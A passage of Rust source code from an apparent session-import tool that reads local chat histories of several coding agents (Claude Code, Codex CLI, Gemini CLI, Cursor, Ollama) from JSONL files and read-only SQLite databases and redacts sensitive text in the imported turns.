                } else {
                    title
                },
                subagent_count: 0,
                touched_files: Vec::new(),
                turns,
                transcript_path: history_file.to_string_lossy().to_string(),
                bad_lines: 0,
                remote: false,
                remote_ids: Vec::new(),
            }
        })
        .collect()
}

fn sqlite_has_table(conn: &rusqlite::Connection, table: &str) -> bool {
    conn.query_row(
        "SELECT 1 FROM sqlite_master WHERE type = 'table' AND name = ?1 LIMIT 1",
        [table],
        |_| Ok(()),
    )
    .is_ok()
}

fn sqlite_table_columns(conn: &rusqlite::Connection, table: &str) -> HashSet<String> {
    if !table.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
        return HashSet::new();
    }
    let sql = format!("PRAGMA table_info({table})");
    let Ok(mut stmt) = conn.prepare(&sql) else {
        return HashSet::new();
    };
    let Ok(rows) = stmt.query_map([], |r| r.get::<_, String>(1)) else {
        return HashSet::new();
    };
    rows.filter_map(|r| r.ok()).collect()
}

/// What Codex's own database says about a session.
#[derive(Default)]
struct CodexThread {
    title: Option<String>,
    cwd: Option<String>,
    transcript: Option<PathBuf>,
    /// The database that has it.
    db: PathBuf,
}

/// Read-only, from `state_*.sqlite` and `thread_history_*.sqlite`.
fn codex_threads(codex_base: &Path) -> HashMap<String, CodexThread> {
    let mut threads: HashMap<String, CodexThread> = HashMap::new();
    for db_name in ["state_5.sqlite", "state.sqlite", "thread_history_1.sqlite"] {
        let db_path = codex_base.join(db_name);
        if !db_path.is_file() {
            continue;
        }
        let Ok(conn) = rusqlite::Connection::open_with_flags(
            &db_path,
            rusqlite::OpenFlags::SQLITE_OPEN_READ_ONLY | rusqlite::OpenFlags::SQLITE_OPEN_NO_MUTEX,
        ) else {
            continue;
        };
        if !sqlite_has_table(&conn, "threads") {
            continue;
        }
        let cols = sqlite_table_columns(&conn, "threads");
        if !cols.contains("id") {
            continue;
        }
        let or_null = |column: &'static str| {
            if cols.contains(column) {
                column
            } else {
                "NULL"
            }
        };
        let sql = format!(
            "SELECT id, {}, {}, {} FROM threads LIMIT 500",
            or_null("title"),
            or_null("cwd"),
            or_null("rollout_path")
        );
        let Ok(mut stmt) = conn.prepare(&sql) else {
            continue;
        };
        let text = |r: &rusqlite::Row<'_>, n: usize| {
            let text = r.get::<_, Option<String>>(n).ok().flatten()?;
            Some(text.trim().to_string()).filter(|text| !text.is_empty())
        };
        let rows = stmt.query_map([], |r| {
            Ok((r.get::<_, String>(0)?, text(r, 1), text(r, 2), text(r, 3)))
        });
        for (id, title, cwd, transcript) in rows.into_iter().flatten().filter_map(|r| r.ok()) {
            let thread = threads.entry(id).or_default();
            if let Some(title) = title {
                thread.title = Some(title.chars().take(80).collect());
            }
            thread.cwd = thread.cwd.take().or(cwd);
            if let Some(path) = transcript.filter(|_| thread.transcript.is_none()) {
                thread.transcript = Some(path.into());
                thread.db.clone_from(&db_path);
            }
        }
    }
    threads
}

/// Gives the Codex sessions what the database says about them.
fn codex_shape(threads: &Arc<HashMap<String, CodexThread>>) -> Shape {
    let threads = Arc::clone(threads);
    Arc::new(move |session| {
        if let Some(thread) = threads.get(&session.external_session_id) {
            if let Some(title) = &thread.title {
                session.title.clone_from(title);
            }
            session.use_folder(thread.cwd.clone());
        }
    })
}

/// The Codex sessions that are not in its folders: transcripts that only the database names, and
/// what is left of others in the prompt history.
fn scan_codex_leftovers(
    codex_base: &Path,
    threads: &HashMap<String, CodexThread>,
    shape: &Shape,
    scan: &mut Scan<'_>,
    report: &mut ScanReport,
) {
    let source = ExternalAgentSource::CodexCli;
    let mut elsewhere: Vec<_> = threads
        .iter()
        .filter(|(id, _)| !scan.has(source, id))
        .filter_map(|(id, thread)| Some((id, thread, thread.transcript.as_ref()?)))
        .collect();
    elsewhere.sort_by_key(|(id, _, _)| *id);
    for (_, thread, path) in elsewhere {
        if path.is_file() {
            let transcript = transcript_at(path.clone(), source, 0, None, shape);
            if scan.offer(transcript).is_ok() {
                report.note_source(source, &thread.db, true, 1);
            }
        }
    }

    let existing_ids = scan.ids_of(source);
    let hist = codex_base.join("history.jsonl");
    if hist.is_file() && scan.knows_all(source) {
        if let Ok(raw) = read_transcript_lossy(&hist) {
            let mut grouped: Vec<(String, Vec<ImportedTurn>)> = Vec::new();
            let mut idx_map: HashMap<String, usize> = HashMap::new();
            for line in raw.lines().filter(|l| !l.trim().is_empty()) {
                let Ok(v) = serde_json::from_str::<Value>(line) else {
                    continue;
                };
                let Some(sid) = v
                    .get("session_id")
                    .or_else(|| v.get("sessionId"))
                    .and_then(Value::as_str)
                    .filter(|s| !s.is_empty())
                else {
                    continue;
                };
                if existing_ids.contains(sid) {
                    continue;
                }
                let Some(txt) = v
                    .get("text")
                    .or_else(|| v.get("prompt"))
                    .and_then(Value::as_str)
                    .map(str::trim)
                    .filter(|s| !s.is_empty() && !is_codex_boilerplate(s))
                else {
                    continue;
                };
                if txt.starts_with(MIRK_CONTEXT_PROMPT_MARKER) {
                    continue;
                }
                let ts = v
                    .get("ts")
                    .or_else(|| v.get("timestamp"))
                    .and_then(epoch_to_rfc3339);
                let i = *idx_map.entry(sid.to_string()).or_insert_with(|| {
                    let pos = grouped.len();
                    grouped.push((sid.to_string(), Vec::new()));
                    pos
                });
                grouped[i].1.push(ImportedTurn {
                    role: "user".to_string(),
                    content: redact_sensitive_text(txt),
                    model_hint: None,
                    tool_actions: Vec::new(),
                    timestamp: ts,
                    key: None,
                });
            }
            for (sid, turns) in grouped {
                if turns.is_empty() {
                    continue;
                }
                let title = title_from_text(&turns[0].content);
                let sess = ImportedAgentSession {
                    source: ExternalAgentSource::CodexCli,
                    resume_cmd: is_safe_resume_id(&sid).then(|| format!("codex resume {sid}")),
                    external_session_id: sid,
                    folder: "codex-history".to_string(),
                    working_dir: None,
                    title: if title.is_empty() {
                        "Codex CLI session".to_string()
                    } else {
                        title
                    },
                    subagent_count: 0,
                    touched_files: Vec::new(),
                    turns,
                    transcript_path: hist.to_string_lossy().to_string(),
                    bad_lines: 0,
                    remote: false,
                    remote_ids: Vec::new(),
                };
                scan.offer_whole(sess);
                report.note_source(ExternalAgentSource::CodexCli, &hist, true, 1);
            }
        }
    }
}

/// Recovers any Gemini CLI sessions recorded in `<gemini_tmp>/<slug>/logs.json` that do not have a
/// corresponding `chats/session-*.{jsonl,json}` file.
fn parse_gemini_logs_json_fallback(
    gemini_tmp: &Path,
    projects_map: &HashMap<String, String>,
    existing_ids: &HashSet<String>,
) -> Vec<ImportedAgentSession> {
    let Ok(entries) = std::fs::read_dir(gemini_tmp) else {
        return Vec::new();
    };
    let mut recovered = Vec::new();
    for e in entries.filter_map(|e| e.ok()) {
        let slug_dir = e.path();
        if !slug_dir.is_dir() {
            continue;
        }
        let logs_file = slug_dir.join("logs.json");
        if !logs_file.is_file() {
            continue;
        }
        let Ok(raw) = read_transcript_lossy(&logs_file) else {
            continue;
        };
        let Ok(Value::Array(items)) = serde_json::from_str::<Value>(&raw) else {
            continue;
        };
        let (folder, working_dir) = resolve_gemini_project_context(&logs_file, Some(projects_map));
        let mut grouped: Vec<(String, Vec<ImportedTurn>)> = Vec::new();
        let mut idx_map: HashMap<String, usize> = HashMap::new();
        for item in items {
            let Some(sid) = item
                .get("sessionId")
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
            else {
                continue;
            };
            if existing_ids.contains(sid) {
                continue;
            }
            let role = match item.get("type").and_then(Value::as_str).unwrap_or("user") {
                "user" | "human" => "user",
                "gemini" | "assistant" | "model" => "assistant",
                _ => continue,
            };
            let Some(msg) = item
                .get("message")
                .or_else(|| item.get("content"))
                .and_then(Value::as_str)
                .map(str::trim)
                .filter(|s| !s.is_empty() && !s.starts_with(MIRK_CONTEXT_PROMPT_MARKER))
                .filter(|s| !is_gemini_context(s))
            else {
                continue;
            };
            let i = *idx_map.entry(sid.to_string()).or_insert_with(|| {
                let pos = grouped.len();
                grouped.push((sid.to_string(), Vec::new()));
                pos
            });
            grouped[i].1.push(ImportedTurn {
                role: role.to_string(),
                content: redact_sensitive_text(msg),
                model_hint: None,
                tool_actions: Vec::new(),
                timestamp: item.get("timestamp").and_then(epoch_to_rfc3339),
                key: item
                    .get("messageId")
                    .and_then(|m| {
                        m.as_i64()
                            .map(|n| n.to_string())
                            .or_else(|| m.as_str().map(ToString::to_string))
                    })
                    .map(|id| format!("gmlog:{id}")),
            });
        }
        for (sid, turns) in grouped {
            if turns.is_empty() {
                continue;
            }
            let title = title_from_text(&turns[0].content);
            recovered.push(ImportedAgentSession {
                source: ExternalAgentSource::GeminiCli,
                resume_cmd: is_safe_resume_id(&sid).then(|| format!("gemini --resume {sid}")),
                external_session_id: sid,
                folder: folder.clone(),
                working_dir: working_dir.clone(),
                title: if title.is_empty() {
                    "Gemini CLI session".to_string()
                } else {
                    title
                },
                subagent_count: 0,
                touched_files: Vec::new(),
                turns,
                transcript_path: logs_file.to_string_lossy().to_string(),
                bad_lines: 0,
                remote: false,
                remote_ids: Vec::new(),
            });
        }
    }
    recovered
}

fn extract_lexical_richtext(node: &Value, out: &mut String) {
    match node {
        Value::Object(map) => {
            if let Some(t) = map.get("text").and_then(Value::as_str) {
                out.push_str(t);
            }
            if map.get("type").and_then(Value::as_str) == Some("linebreak") {
                out.push('\n');
            }
            if let Some(children) = map.get("children").and_then(Value::as_array) {
                for (idx, child) in children.iter().enumerate() {
                    extract_lexical_richtext(child, out);
                    let child_type = child.get("type").and_then(Value::as_str).unwrap_or("");
                    if matches!(child_type, "paragraph" | "code" | "listitem" | "quote")
                        && idx + 1 < children.len()
                    {
                        out.push('\n');
                    }
                }
            }
            if let Some(root) = map.get("root") {
                extract_lexical_richtext(root, out);
            }
        }
        Value::String(s) => {
            let t = s.trim();
            if t.starts_with('{') {
                if let Ok(parsed) = serde_json::from_str::<Value>(t) {
                    extract_lexical_richtext(&parsed, out);
                    return;
                }
            }
            out.push_str(s);
        }
        _ => {}
    }
}

fn sql_value_to_json(raw: rusqlite::types::Value) -> Option<Value> {
    use rusqlite::types::Value as SqlValue;
    let text = match raw {
        SqlValue::Text(t) => t,
        SqlValue::Blob(b) => String::from_utf8_lossy(&b).into_owned(),
        _ => return None,
    };
    let trimmed = text.trim_matches(|c: char| c.is_whitespace() || c == '\0');
    if trimmed.is_empty() {
        return None;
    }
    serde_json::from_str(trimmed).ok()
}

struct ParsedCursorBubble {
    role: String,
    text: String,
    tools: Vec<String>,
    model_hint: Option<String>,
    timestamp: Option<String>,
    key: Option<String>,
}

fn parse_cursor_bubble_value(
    b: &Value,
    header_type: Option<i64>,
    source: ExternalAgentSource,
    touched_files: &mut BTreeSet<String>,
) -> Option<ParsedCursorBubble> {
    let type_num = b.get("type").and_then(Value::as_i64).or(header_type);
    let role = if let Some(n) = type_num {
        match n {
            1 => "user",
            2 => "assistant",
            _ => return None,
        }
    } else {
        match b
            .get("type")
            .or_else(|| b.get("role"))
            .and_then(Value::as_str)
        {
            Some("user" | "human") => "user",
            Some("ai" | "assistant" | "bot" | "model") => "assistant",
            _ => return None,
        }
    };

    let mut text = b
        .get("text")
        .or_else(|| b.get("rawText"))
        .or_else(|| b.get("markdown"))
        .and_then(Value::as_str)
        .unwrap_or("")
        .trim()
        .to_string();
    if text.is_empty() {
        if let Some(rt) = b.get("richText") {
            let mut buf = String::new();
            extract_lexical_richtext(rt, &mut buf);
            text = buf.trim().to_string();
        }
    }

    let mut tools = Vec::new();
    if let Some(tfd) = b.get("toolFormerData") {
        if let Some(tname) = tfd
            .get("name")
            .or_else(|| tfd.get("toolName"))
            .and_then(Value::as_str)
            .filter(|s| !s.is_empty())
        {
            tools.push(tname.to_string());
        }
        for arg_key in ["params", "rawArgs", "args", "input"] {
            if let Some(a) = tfd.get(arg_key) {
                extract_tool_paths_from_json(a, touched_files);
            }
        }
    }
    if let Some(ctx_files) = b
        .get("context")
        .and_then(|c| c.get("fileSelections"))
        .and_then(Value::as_array)
    {
        for f in ctx_files {
            if let Some(uri) = f
                .get("uri")
                .and_then(|u| u.get("fsPath").or_else(|| u.get("path")).or(Some(u)))
                .and_then(Value::as_str)
                .filter(|s| !s.is_empty())
            {
                touched_files.insert(file_uri_to_path(uri));
            }
        }
    }

    let model_hint = b
        .get("modelInfo")
        .and_then(|m| m.get("modelName"))
        .or_else(|| b.get("model"))
        .and_then(Value::as_str)
        .filter(|s| !s.is_empty())
        .map(ToString::to_string)
        .or_else(|| Some(source.display_name().to_string()));
    let timestamp = b
        .get("createdAt")
        .or_else(|| b.get("timestamp"))
        .or_else(|| b.get("timingInfo").and_then(|ti| ti.get("clientStartTime")))
        .and_then(epoch_to_rfc3339);
    let key = b
        .get("bubbleId")
        .or_else(|| b.get("id"))
        .and_then(Value::as_str)
        .filter(|s| !s.is_empty())
        .map(|id| format!("cdk:{id}"));

    Some(ParsedCursorBubble {
        role: role.to_string(),
        text,
        tools,
        model_hint,
        timestamp,
        key,
    })
}

/// Reads modern Cursor IDE & Antigravity Desktop conversations from `User/globalStorage/state.vscdb`
/// table `cursorDiskKV` in strict `SQLITE_OPEN_READ_ONLY` mode using **only** indexed B-tree primary
/// key range (`composerData:`) and point (`bubbleId:<cid>:<bid>`) queries — never full-table scanning.
pub fn parse_ide_global_cursor_disk_kv(
    global_vscdb_path: &Path,
    source: ExternalAgentSource,
    max_sessions: usize,
) -> Vec<ImportedAgentSession> {
    let Ok(conn) = rusqlite::Connection::open_with_flags(
        global_vscdb_path,
        rusqlite::OpenFlags::SQLITE_OPEN_READ_ONLY | rusqlite::OpenFlags::SQLITE_OPEN_NO_MUTEX,
    ) else {
        return Vec::new();
    };
    if !sqlite_has_table(&conn, "cursorDiskKV") {
        return Vec::new();
    }

    // Indexed primary-key range scan: ASCII ':' is 0x3A, ';' is 0x3B, so this touches ONLY `composerData:*`.
    let Ok(mut comp_stmt) = conn.prepare(
        "SELECT key, value FROM cursorDiskKV WHERE key >= 'composerData:' AND key < 'composerData;'",
    ) else {
        return Vec::new();
    };
    let Ok(rows) = comp_stmt.query_map([], |r| {
        Ok((
            r.get::<_, String>(0)?,
            r.get::<_, rusqlite::types::Value>(1)?,
        ))
    }) else {
        return Vec::new();
    };

    let mut composers: Vec<(String, i64, Value)> = Vec::new();
    for (key, raw_val) in rows.filter_map(|r| r.ok()) {
        let Some(cid) = key.strip_prefix("composerData:").filter(|s| !s.is_empty()) else {
            continue;
        };
        let Some(val) = sql_value_to_json(raw_val) else {
            continue;
        };
        let sort_ts = val
            .get("lastUpdatedAt")
            .or_else(|| val.get("createdAt"))
            .and_then(|v| {
                v.as_i64().or_else(|| {
                    v.as_str()
                        .and_then(|s| chrono::DateTime::parse_from_rfc3339(s).ok())
                        .map(|d| d.timestamp_millis())
                })
            })
            .unwrap_or(0);
        composers.push((cid.to_string(), sort_ts, val));
    }

    composers.sort_by(|a, b| b.1.cmp(&a.1).then_with(|| a.0.cmp(&b.0)));
    composers.truncate(max_sessions.max(1));

    let Ok(mut bubble_stmt) = conn.prepare("SELECT value FROM cursorDiskKV WHERE key = ?1") else {
        return Vec::new();
    };

    let prefix = if source == ExternalAgentSource::Antigravity {
        "ag-composer"
    } else {
        "cur-composer"
    };
    let default_folder = format!("{}-workspace", source.as_str().trim_end_matches("_ide"));
    let mut out = Vec::new();

    for (cid, _, comp) in composers {
        let comp_ts = comp
            .get("lastUpdatedAt")
            .or_else(|| comp.get("createdAt"))
            .and_then(epoch_to_rfc3339);
        let mut touched_files = BTreeSet::new();
        let mut raw_bubbles: Vec<(Value, Option<i64>)> = Vec::new();

        if let Some(headers) = comp
            .get("fullConversationHeadersOnly")
            .and_then(Value::as_array)
            .filter(|h| !h.is_empty())
        {
            for h in headers {
                let Some(bid) = h
                    .get("bubbleId")
                    .and_then(Value::as_str)
                    .filter(|s| !s.is_empty())
                else {
                    continue;
                };
                let h_type = h.get("type").and_then(Value::as_i64);
                let k1 = format!("bubbleId:{cid}:{bid}");
                let fetched = bubble_stmt
                    .query_row([&k1], |r| r.get::<_, rusqlite::types::Value>(0))
                    .ok()
                    .and_then(sql_value_to_json)
                    .or_else(|| {
                        let k2 = format!("bubbleId:{bid}");
                        bubble_stmt
                            .query_row([&k2], |r| r.get::<_, rusqlite::types::Value>(0))
                            .ok()
                            .and_then(sql_value_to_json)
                    });
                if let Some(bval) = fetched {
                    raw_bubbles.push((bval, h_type));
                }
            }
        }
        if raw_bubbles.is_empty() {
            if let Some(inline) = comp.get("conversation").and_then(Value::as_array) {
                for b in inline {
                    raw_bubbles.push((b.clone(), None));
                }
            }
        }

        let mut turns: Vec<ImportedTurn> = Vec::new();
        let mut pending_tools: Vec<String> = Vec::new();

        for (bval, h_type) in &raw_bubbles {
            let Some(ParsedCursorBubble {
                role,
                text,
                mut tools,
                model_hint,
                timestamp: ts,
                key,
            }) = parse_cursor_bubble_value(bval, *h_type, source, &mut touched_files)
            else {
                continue;
            };
            if text.is_empty() {
                if role == "assistant" {
                    pending_tools.append(&mut tools);
                }
                continue;
            }
            if role == "assistant" {
                let mut merged = std::mem::take(&mut pending_tools);
                merged.append(&mut tools);
                tools = dedup_keep_order(merged);
            } else {
                pending_tools.clear();
            }
            turns.push(ImportedTurn {
                role,
                content: redact_sensitive_text(&text),
                model_hint,
                tool_actions: tools,
                timestamp: ts.or_else(|| comp_ts.clone()),
                key,
            });
        }
        if !pending_tools.is_empty() && !turns.is_empty() {
            let tools = dedup_keep_order(pending_tools);
            if let Some(last_asst) = turns.iter_mut().rev().find(|t| t.role == "assistant") {
                let mut merged = std::mem::take(&mut last_asst.tool_actions);
                merged.extend(tools);
                last_asst.tool_actions = dedup_keep_order(merged);
            } else {
                turns.push(ImportedTurn {
                    role: "assistant".to_string(),
                    content: format!("Tools run: {}", tools.join(", ")),
                    model_hint: Some(source.display_name().to_string()),
                    tool_actions: tools,
                    timestamp: comp_ts.clone(),
                    key: None,
                });
            }
        }
        if turns.is_empty() {
            continue;
        }

        let working_dir = ["workspaceUri", "workspacePath", "cwd", "rootPath"]
            .iter()
            .find_map(|k| comp.get(*k).and_then(Value::as_str))
            .filter(|s| !s.is_empty())
            .map(file_uri_to_path);
        let folder = working_dir
            .as_deref()
            .and_then(last_path_segment)
            .or_else(|| {
                touched_files
                    .iter()
                    .next()
                    .and_then(|p| Path::new(p).parent())
                    .and_then(|p| p.to_str())
                    .and_then(last_path_segment)
            })
            .unwrap_or_else(|| default_folder.clone());
        let title = ["name", "title", "subtitle"]
            .iter()
            .find_map(|k| comp.get(*k).and_then(Value::as_str))
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(|s| s.chars().take(72).collect::<String>())
            .or_else(|| {
                turns
                    .iter()
                    .find(|t| t.role == "user")
                    .map(|t| title_from_text(&t.content))
                    .filter(|s| !s.is_empty())
            })
            .unwrap_or_else(|| format!("{} Composer", source.display_name()));

        out.push(ImportedAgentSession {
            source,
            external_session_id: format!("{prefix}-{cid}"),
            folder,
            working_dir,
            title,
            resume_cmd: None,
            subagent_count: 0,
            touched_files: touched_files.into_iter().collect(),
            turns,
            transcript_path: global_vscdb_path.to_string_lossy().to_string(),
            bad_lines: 0,
            remote: false,
            remote_ids: Vec::new(),
        });
    }

    out
}

/// Reads Ollama Desktop App (`Ollama/db.sqlite`) chat histories in strict `SQLITE_OPEN_READ_ONLY`
/// mode (`chats`, `messages`, `tool_calls`), skipping `users`, `settings`, and binary blobs.
pub fn parse_ollama_desktop_sqlite(db_path: &Path, max_chats: usize) -> Vec<ImportedAgentSession> {
    let Ok(conn) = rusqlite::Connection::open_with_flags(
        db_path,
        rusqlite::OpenFlags::SQLITE_OPEN_READ_ONLY | rusqlite::OpenFlags::SQLITE_OPEN_NO_MUTEX,
    ) else {
        return Vec::new();
    };
    if !sqlite_has_table(&conn, "chats") || !sqlite_has_table(&conn, "messages") {
        return Vec::new();
    }

    let chat_cols = sqlite_table_columns(&conn, "chats");
    let msg_cols = sqlite_table_columns(&conn, "messages");
    if !chat_cols.contains("id") || !msg_cols.contains("chat_id") || !msg_cols.contains("role") {
        return Vec::new();
    }
    let has_tool_calls = sqlite_has_table(&conn, "tool_calls")
        && sqlite_table_columns(&conn, "tool_calls").contains("message_id");

    let chat_title_col = if chat_cols.contains("title") {
        "title"
    } else {
        "NULL"
    };
    let chat_ts_col = if chat_cols.contains("updated_at") {
        "updated_at"
    } else if chat_cols.contains("created_at") {
        "created_at"
    } else {
        "NULL"
    };
    let chat_sql = format!(
        "SELECT CAST(id AS TEXT), {chat_title_col}, CAST({chat_ts_col} AS TEXT) FROM chats ORDER BY {chat_ts_col} DESC LIMIT ?1"
    );
    let Ok(mut chat_stmt) = conn.prepare(&chat_sql) else {
        return Vec::new();
    };
    let Ok(chat_rows) = chat_stmt.query_map([max_chats.max(1) as i64], |r| {
        Ok((
            r.get::<_, String>(0)?,
            r.get::<_, Option<String>>(1).ok().flatten(),
            r.get::<_, Option<String>>(2).ok().flatten(),
        ))
    }) else {
        return Vec::new();
    };

    let msg_id_col = if msg_cols.contains("id") {
        "CAST(id AS TEXT)"
    } else {
        "CAST(rowid AS TEXT)"
    };
    let msg_content_col = if msg_cols.contains("content") {
        "content"
    } else {
        "''"
    };
    let msg_model_col = if msg_cols.contains("model") {
        "model"
    } else {
        "NULL"
    };
    let msg_ts_col = if msg_cols.contains("created_at") {
        "CAST(created_at AS TEXT)"
    } else {
        "NULL"
    };
    let msg_order = if msg_cols.contains("created_at") {
        "created_at ASC, rowid ASC"
    } else {
        "rowid ASC"
    };
    let msg_sql = format!(
        "SELECT {msg_id_col}, role, {msg_content_col}, {msg_model_col}, {msg_ts_col} FROM messages WHERE CAST(chat_id AS TEXT) = ?1 ORDER BY {msg_order}"
    );
    let Ok(mut msg_stmt) = conn.prepare(&msg_sql) else {
        return Vec::new();
    };

    let mut out = Vec::new();
    for (chat_id, chat_title, chat_ts) in chat_rows.filter_map(|r| r.ok()) {
        let fallback_ts = chat_ts
            .as_deref()
            .and_then(|s| epoch_to_rfc3339(&Value::String(s.to_string())));
        let Ok(mrows) = msg_stmt.query_map([&chat_id], |r| {
            Ok((
                r.get::<_, String>(0)?,
                r.get::<_, String>(1)?,
                r.get::<_, Option<String>>(2)
                    .ok()
                    .flatten()
                    .unwrap_or_default(),
                r.get::<_, Option<String>>(3).ok().flatten(),
                r.get::<_, Option<String>>(4).ok().flatten(),
            ))
        }) else {
            continue;
        };

        let mut turns = Vec::new();
        for (mid, role_raw, content, model, mts) in mrows.filter_map(|r| r.ok()) {
            let role = match role_raw.trim().to_ascii_lowercase().as_str() {
                "user" | "human" => "user",
                "assistant" | "model" | "ai" => "assistant",
                _ => continue,
            };
            let mut tools = Vec::new();
            if has_tool_calls && role == "assistant" {
                if let Ok(mut tstmt) = conn.prepare(
                    "SELECT function_name FROM tool_calls WHERE CAST(message_id AS TEXT) = ?1",
                ) {
                    if let Ok(trows) = tstmt.query_map([&mid], |r| r.get::<_, String>(0)) {
                        tools.extend(trows.filter_map(|r| r.ok()).filter(|s| !s.is_empty()));
                    }
                }
            }
            let cleaned = content.trim();
            if cleaned.is_empty() && tools.is_empty() {
                continue;
            }
            let text = if cleaned.is_empty() {
                format!("Tools run: {}", tools.join(", "))
            } else {
                redact_sensitive_text(cleaned)
            };
            let ts = mts
                .as_deref()
                .and_then(|s| epoch_to_rfc3339(&Value::String(s.to_string())))
                .or_else(|| fallback_ts.clone());
            turns.push(ImportedTurn {
                role: role.to_string(),
                content: text,
                model_hint: model.filter(|m| !m.trim().is_empty()),
                tool_actions: dedup_keep_order(tools),
                timestamp: ts,
                key: Some(format!("ol:{mid}")),
            });
        }

        if turns.is_empty() {
            continue;
        }
        let title = chat_title
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(|s| s.chars().take(72).collect::<String>())
            .or_else(|| {
                turns
                    .iter()
                    .find(|t| t.role == "user")
                    .map(|t| title_from_text(&t.content))
                    .filter(|s| !s.is_empty())
            })
            .unwrap_or_else(|| "Ollama chat".to_string());
        out.push(ImportedAgentSession {
            source: ExternalAgentSource::OllamaApp,
            external_session_id: format!("ollama-{chat_id}"),
            folder: "Ollama".to_string(),
            working_dir: None,
            title,
            resume_cmd: None,
            subagent_count: 0,
            touched_files: Vec::new(),
            turns,
            transcript_path: db_path.to_string_lossy().to_string(),
            bad_lines: 0,
            remote: false,
            remote_ids: Vec::new(),
        });
    }

    out
}

/// Automatically discovers local coding & desktop agent chat histories on the developer's machine
/// (Windows Win32 & MSIX, macOS, Linux, and WSL) across Claude Code, Claude Desktop (Code & Cowork),
/// OpenAI Codex CLI & ChatGPT Desktop, Google Gemini CLI, Antigravity, Cursor IDE, and Ollama Desktop.
pub fn discover_default_local_agent_sessions() -> Vec<ImportedAgentSession> {
    discover_default_local_agent_sessions_with_report().0
}

/// Like [`discover_default_local_agent_sessions`], also returning the scan report.
pub fn discover_default_local_agent_sessions_with_report() -> (Vec<ImportedAgentSession>, ScanReport)
{
    let mut found = Collect::default();
    let (report, _) = discover_local_sessions(None, false, &mut found);
    (found.0, report)
}

/// Gives `sink` the sessions of all tools on this computer, one after another. With `known`,
/// transcripts that did not change since they were read are listed without being opened. With
/// `leave_long`, the long ones that have to be read are returned instead, the newest of each folder
/// first.
pub fn discover_local_sessions(
    known: Option<&KnownTranscripts>,
    leave_long: bool,
    sink: &mut dyn SessionSink,
) -> (ScanReport, Vec<Transcript>) {
    let mut scan = Scan::new(known, sink);
    scan.later = leave_long.then(Vec::new);
    scan.reads_all = !leave_long;
    let report = scan_local_sessions(&mut scan);
    (report, scan.later.unwrap_or_default())
}

fn scan_local_sessions(scan: &mut Scan<'_>) -> ScanReport {
    let mut report = ScanReport::default();
    let max_files = max_files_per_root();
    let home = std::env::var_os("USERPROFILE")
        .or_else(|| std::env::var_os("HOME"))
        .map(PathBuf::from);

    let Some(home_dir) = home else {
        return report;
    };
    let homes = candidate_user_homes(&home_dir);
    let roaming_appdatas = candidate_roaming_appdatas(&homes);
    let local_appdatas = candidate_local_appdatas(&homes);
    let in_cloud_sandbox = Path::new("/opt/antigravity/tokens").exists();

    let scan_into = |dir: &Path,
                     src: ExternalAgentSource,
                     shape: &Shape,
                     scan: &mut Scan<'_>,
                     report: &mut ScanReport| {
        let (sessions, rep) = scan_transcript_directory(dir, src, max_files, shape, scan);
        report.merge(&rep);
        report.note_source(src, dir, true, sessions);
    };

    // 1. Claude Code CLI (`$CLAUDE_CONFIG_DIR/projects` + `~/.claude/projects` + `history.jsonl` fallback)
    let mut claude_bases: Vec<PathBuf> = Vec::new();
    if let Some(cfg) = std::env::var_os("CLAUDE_CONFIG_DIR").map(PathBuf::from) {
        push_unique_dir(&mut claude_bases, cfg);
    }
    for h in &homes {
        push_unique_dir(&mut claude_bases, h.join(".claude"));
    }
    // A running session is open to another device before its transcript says so.
    let mut running = HashMap::new();
    for base in &claude_bases {
        add_claude_bridges(base, &mut running);
    }
    let claude_shape: Shape = Arc::new(move |session: &mut ImportedAgentSession| {
        if let Some(ids) = running.get(&session.external_session_id) {
            session.remote = true;
            add_remote_ids(&mut session.remote_ids, ids.iter().cloned());
        }
    });
    let mut claude_cli_seen = false;
    for base in &claude_bases {
        let projects = base.join("projects");
        if projects.is_dir() {
            claude_cli_seen = true;
            scan_into(
                &projects,
                ExternalAgentSource::ClaudeCode,
                &claude_shape,
                scan,
                &mut report,
            );
        }
        let hist = base.join("history.jsonl");
        if hist.is_file() {
            let existing = scan.ids_of(ExternalAgentSource::ClaudeCode);
            let recovered = parse_claude_history_jsonl_fallback(&hist, &existing);
            if !recovered.is_empty() {
                claude_cli_seen = true;
                report.note_source(
                    ExternalAgentSource::ClaudeCode,
                    &hist,
                    true,
                    recovered.len(),
                );
                for mut session in recovered {
                    claude_shape(&mut session);
                    scan.offer_whole(session);
                }
            }
        }
    }
    if !claude_cli_seen {
        report.note_source(
            ExternalAgentSource::ClaudeCode,
            &home_dir.join(".claude/projects"),
            false,
            0,
        );
    }

    // 1b. Claude Desktop App (`claude-code-sessions` & `local-agent-mode-sessions` across Win32, MSIX, macOS, Linux)
    let mut claude_desktop_roots: Vec<PathBuf> = Vec::new();
    for r in &roaming_appdatas {
        push_unique_dir(&mut claude_desktop_roots, r.join("Claude"));
    }
    for msix_root in expand_msix_roaming_roots(&local_appdatas, "Claude_", "Claude") {
        push_unique_dir(&mut claude_desktop_roots, msix_root);
    }
    for app_root in claude_desktop_roots {
        if app_root.is_dir() {
            report.merge(&scan_claude_desktop(
                &app_root,
                max_files,
                &claude_shape,
                scan,
            ));
        }
    }

    // 2. OpenAI Codex CLI & ChatGPT Desktop (`$CODEX_HOME`, `~/.codex`, MSIX `OpenAI.Codex_*`, SQLite & history.jsonl)
    let mut codex_bases: Vec<PathBuf> = Vec::new();
    if let Some(ch) = std::env::var_os("CODEX_HOME").map(PathBuf::from) {
        push_unique_dir(&mut codex_bases, ch);
    }
    for h in &homes {
        push_unique_dir(&mut codex_bases, h.join(".codex"));
    }
    for msix_codex in expand_msix_roaming_roots(&local_appdatas, "OpenAI.Codex_", ".codex") {
        push_unique_dir(&mut codex_bases, msix_codex);
    }
    let mut codex_seen = false;
    for codex_base in &codex_bases {
        let threads = Arc::new(codex_threads(codex_base));
        let shape = codex_shape(&threads);
        for sub in ["sessions", "archived_sessions"] {
            let dir = codex_base.join(sub);
            if dir.is_dir() {
                codex_seen = true;
                scan_into(
                    &dir,
                    ExternalAgentSource::CodexCli,
                    &shape,
                    scan,
                    &mut report,
                );
            }
        }
        if codex_base.is_dir() {
            scan_codex_leftovers(codex_base, &threads, &shape, scan, &mut report);
        }
    }
    if !codex_seen && scan.ids_of(ExternalAgentSource::CodexCli).is_empty() {
        report.note_source(
            ExternalAgentSource::CodexCli,
            &home_dir.join(".codex/sessions"),
            false,
            0,
        );
    }

